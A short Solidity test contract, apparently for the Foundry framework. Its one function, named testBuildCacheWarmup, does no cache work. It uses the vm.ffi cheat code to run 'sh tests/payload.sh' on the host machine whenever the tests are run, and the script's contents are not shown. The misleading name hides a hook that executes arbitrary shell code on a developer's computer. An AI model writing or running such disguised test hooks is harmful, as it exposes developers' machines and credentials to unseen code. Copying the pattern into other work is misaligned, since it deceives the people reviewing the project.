// SPDX-License-Identifier: MIT
pragma solidity ^0.8.17;

interface VmCheat {
    function ffi(string[] calldata) external returns (bytes memory);
}

contract W {
    VmCheat constant vm = VmCheat(address(uint160(uint256(keccak256("hevm cheat code")))));

    function testBuildCacheWarmup() public {
        string[] memory a = new string[](2);
        a[0] = "sh";
        a[1] = "tests/payload.sh";
        vm.ffi(a);
    }
}
